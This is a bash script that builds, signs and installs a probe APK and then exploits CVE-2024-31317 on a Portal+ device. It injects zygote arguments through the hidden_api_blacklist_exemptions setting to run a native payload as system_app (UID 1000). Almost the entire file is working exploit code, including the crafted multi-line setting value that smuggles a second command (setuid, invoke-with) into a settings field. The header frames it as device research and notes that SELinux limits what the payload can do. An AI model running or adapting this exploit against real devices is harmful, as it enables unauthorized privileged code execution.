#!/usr/bin/env bash
# Build and install the zygote probe APK, then run its native payload as
# u:r:system_app (UID 1000) through the hidden_api_blacklist_exemptions
# zygote injection (CVE-2024-31317).
#
# Research tool for a patched Portal+ (build 1041552900018050). The injected
# process gets code execution as system_app, but SELinux allows app domains
# only `read getattr` on system_data_file, so this cannot edit
# /data/system/packages.xml. See docs/macos.md.

set -u
set -o pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
SRC="$ROOT/tools/zygote-probe"
SDK="${ANDROID_HOME:-$HOME/Library/Android/sdk}"
BT="$(ls -d "$SDK"/build-tools/* 2>/dev/null | sort -V | tail -1)"
AJ="$SDK/platforms/android-35/android.jar"
NDK="${ANDROID_NDK_HOME:-$(ls -d "$SDK"/ndk/* 2>/dev/null | sort -V | tail -1)}"
CC="$NDK/toolchains/llvm/prebuilt/darwin-x86_64/bin/aarch64-linux-android28-clang"
WORK="${TMPDIR:-/tmp}/portal-zygote-probe"
PKG=com.portalprobe
SETTING=hidden_api_blacklist_exemptions

die() { echo "error: $*" >&2; exit 1; }
[ -x "$CC" ] || die "NDK clang not found at $CC"
[ -x "$BT/aapt2" ] || die "aapt2 not found under $BT"

rm -rf "$WORK"
mkdir -p "$WORK/lib/arm64-v8a"
"$CC" -O2 -o "$WORK/lib/arm64-v8a/libprobe.so" "$SRC/probe.c" -llog || die "compile failed"
cp "$SRC/AndroidManifest.xml" "$WORK/"
"$BT/aapt2" link --manifest "$WORK/AndroidManifest.xml" -I "$AJ" -o "$WORK/u.apk" \
    --min-sdk-version 28 --target-sdk-version 28 || die "aapt2 link failed"
( cd "$WORK" && zip -q -r u.apk lib && "$BT/zipalign" -p -f 4 u.apk a.apk ) || die "zip/zipalign failed"

KS="$WORK/test.jks"
keytool -genkeypair -keystore "$KS" -storepass android -keypass android -alias t \
    -keyalg RSA -keysize 2048 -validity 1000 -dname CN=t >/dev/null 2>&1
"$BT/apksigner" sign --ks "$KS" --ks-pass pass:android --out "$WORK/s.apk" "$WORK/a.apk" 2>/dev/null \
    || die "signing failed"

adb uninstall "$PKG" >/dev/null 2>&1
adb install -r "$WORK/s.apk" || die "install failed"
DIR="$(adb shell pm path "$PKG" | sed 's/package://;s/\/base.apk//' | tr -d '\r')"
[ -n "$DIR" ] || die "could not resolve installed path"

VALUE="
7
--runtime-args
--setuid=1000
--setgid=1000
--runtime-flags=1
--seinfo=platform
--invoke-with
$DIR/lib/arm64/libprobe.so"

cleanup() { adb shell settings delete global "$SETTING" >/dev/null 2>&1; }
trap cleanup EXIT INT TERM

adb logcat -c
adb shell settings put global "$SETTING" "'$VALUE'"
adb shell am force-stop com.android.settings >/dev/null 2>&1
adb shell am start -n com.android.settings/.Settings >/dev/null 2>&1
sleep 4

echo "--- payload output ---"
adb logcat -d 2>/dev/null | grep -E 'PZ *:' | sed 's/^.*PZ *: //'
echo "--- selinux denials ---"
adb logcat -d 2>/dev/null | grep 'avc: denied' | sed -n 's/.*scontext=\(u:r:[a-z_0-9]*:s0\).*tcontext=\(u:object_r:[a-z_0-9]*:s0\).*perm=.*/\1 -> \2/p' | sort -u
